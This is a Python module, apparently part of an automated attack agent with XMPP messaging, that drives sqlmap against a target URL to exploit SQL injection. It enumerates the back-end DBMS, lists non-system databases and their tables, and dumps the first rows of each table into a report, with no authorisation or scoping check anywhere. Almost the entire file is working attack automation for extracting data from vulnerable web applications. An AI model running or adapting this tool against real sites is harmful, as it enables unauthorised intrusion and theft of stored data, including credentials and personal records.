import subprocess
import json
import time

common_mysql_dbs = ["information_schema", "mysql", "performance_schema"]

def __get_sql_command(target:str, command_index:int):

    sqlmap_commands = [f"sqlmap -u {target} --batch --banner",
                       f"sqlmap -u {target} --batch --passwords",
                       f"sqlmap -u {target} --batch --dbs",
                       f"sqlmap -u {target} --batch --tables -D database",
                       f"sqlmap -u {target} --batch --dump -T table -D database"]

    return sqlmap_commands[command_index]


# FIX: Non-blocking subprocess execution so XMPP keepalive stays alive.
# subprocess.run() blocks the entire Python process for minutes,
# causing ejabberd to kill the connection due to missed keepalives.
def __run_command_nonblocking(command_split):
    """Run a command without blocking the event loop entirely.
    Uses Popen + poll loop with small sleeps so other threads
    (like aioxmpp keepalive) can still run."""

    process = subprocess.Popen(
        command_split,
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
        text=True
    )

    # Poll instead of blocking wait — gives XMPP threads time to breathe
    while process.poll() is None:
        time.sleep(0.5)

    stdout, stderr = process.communicate()

    # Create a result object similar to subprocess.run return
    class Result:
        pass
    result = Result()
    result.stdout = stdout
    result.stderr = stderr
    result.returncode = process.returncode
    return result


# Runs shell code to find all databases in the target service.
def __run_find_dbs(target:str):

    command_split = __get_sql_command(target, 2).split(" ")
    shell_output = __run_command_nonblocking(command_split)
    return shell_output

# Retrives info such as DBMS type and list of databases.
def __parse_sqlmap_dbs_output(shell_output: str):

    # FIX: Initialize with default so it never crashes
    dbms_type = "Unknown"
    databases = []

    # Split strtings by newline
    split_output = shell_output.split("\n")

    # Strip whitespaces on the begining and end of the string.
    split_output = [item.strip() for item in split_output]

    # Recursive method for finding all DB names outputed by SQLMap tool.
    def find_db_names(item:str):

        next_item = split_output[split_output.index(item)+1]

        if "[*]" in next_item:
            next_item_split = next_item.split(" ")
            databases.append(next_item_split[1])

            find_db_names(next_item)

        else:
            return databases


    for item in split_output:

        # Find DBMS type.
        if "back-end DBMS" in item:
            dbms_type = item.split(" ")
            dbms_type = " ".join(dbms_type[2:])

        # Find DBs
        if "available databases" in item:

            if item is not split_output[-1]:
                find_db_names(item)

    databases = [db_name for db_name in databases if db_name not in common_mysql_dbs]

    return databases, dbms_type

# Runs shell code to find all tables in a given database.
def __run_find_tables(target:str, db_name: str):

    command_split = __get_sql_command(target, 3).split(" ")

    # Add database name to SQLMap command.
    command_split[-1] = db_name

    shell_output = __run_command_nonblocking(command_split)
    return shell_output

# Retrives all table names from a given databse.
def __parse_sqlmap_tables_output(shell_output: str):

    tables = []

    # Split strtings by newline
    split_output = shell_output.split("\n")

    # Strip whitespaces on the begining and end of the string.
    split_output = [item.strip() for item in split_output]

    # Recursive method for finding all table names outputed by SQLMap tool.
    def find_table_names(item:str):

        next_item = split_output[split_output.index(item)+1]

        if '|' in next_item:
            next_item_split = next_item.split(" ")
            tables.append(next_item_split[1])

            find_table_names(next_item)

        else:
            return tables


    for item in split_output:

        # Find tables
        if '+' in item:

            if item is not split_output[-1]:
                find_table_names(item)

    tables = list(set(tables))

    return list(tables)

# Runs shell code to dump table content.
def __run_table_dump(target:str, table_name:  str, db_name: str):

    command_split = __get_sql_command(target, 4).split(" ")

    # Add database name to SQLMap command.
    command_split[-1] = db_name

    # Add table name to SQLMap command.
    command_split[-3] = table_name

    shell_output = __run_command_nonblocking(command_split)
    return shell_output

#  Retrives 5 rows of a given db table.
def __parse_sqlmap_table_dump_output(shell_output: str):

    rows = []
    first_plus = True

    # Split strtings by newline
    split_output = shell_output.split("\n")

    # Strip whitespaces on the begining and end of the string.
    split_output = [item.strip() for item in split_output]

    # Return first couple of rows from the db table dump.
    for item in split_output:

        if '+' in item and first_plus:

            first_plus = False

            for i in range(1,7):

                next_item = split_output[split_output.index(item)+i]

                if '|' == next_item[0]:

                    rows.append(next_item)


    return list(rows)


# Function that runs entire SQLinjection exploit.
def run_sql_injection(target: str) -> dict:

    retrived_data = {
        "target":f"{target}",
        "dbms_type": "",
        "databases":{},
        "tables":{}
    }

    # FIX: Ensure the target URL has a test value for the parameter
    if target.endswith("="):
        target = target + "1"

    print(f"  SQLinjector running sqlmap on: {target}")

    # Find all databases.
    sqlamp_dbs_output = __run_find_dbs(target)

    try:
        dbs, dbms_type = __parse_sqlmap_dbs_output(sqlamp_dbs_output.stdout)
    except Exception as e:
        print(f"  SQLinjector: sqlmap dbs parsing failed: {e}")
        retrived_data["dbms_type"] = "Detection failed"
        return retrived_data

    # Store found results in report.
    retrived_data["dbms_type"] = dbms_type

    # Search all databases for all tables.
    for db in dbs:

        try:
            sqlmap_tables_output = __run_find_tables(target, db)
            tables_list = __parse_sqlmap_tables_output(sqlmap_tables_output.stdout)
        except Exception as e:
            print(f"  SQLinjector: sqlmap tables parsing failed for {db}: {e}")
            tables_list = []

        # Store found tables to report.
        retrived_data["databases"][db] = tables_list

        for table in tables_list:

            try:
                sqlmap_table_dump_output = __run_table_dump(target, table, db)
                rows_dump = __parse_sqlmap_table_dump_output(sqlmap_table_dump_output.stdout)
            except Exception as e:
                print(f"  SQLinjector: sqlmap dump parsing failed for {table}: {e}")
                rows_dump = []

            # Store first 5 table rows to report.
            retrived_data["tables"][table] = rows_dump

    return retrived_data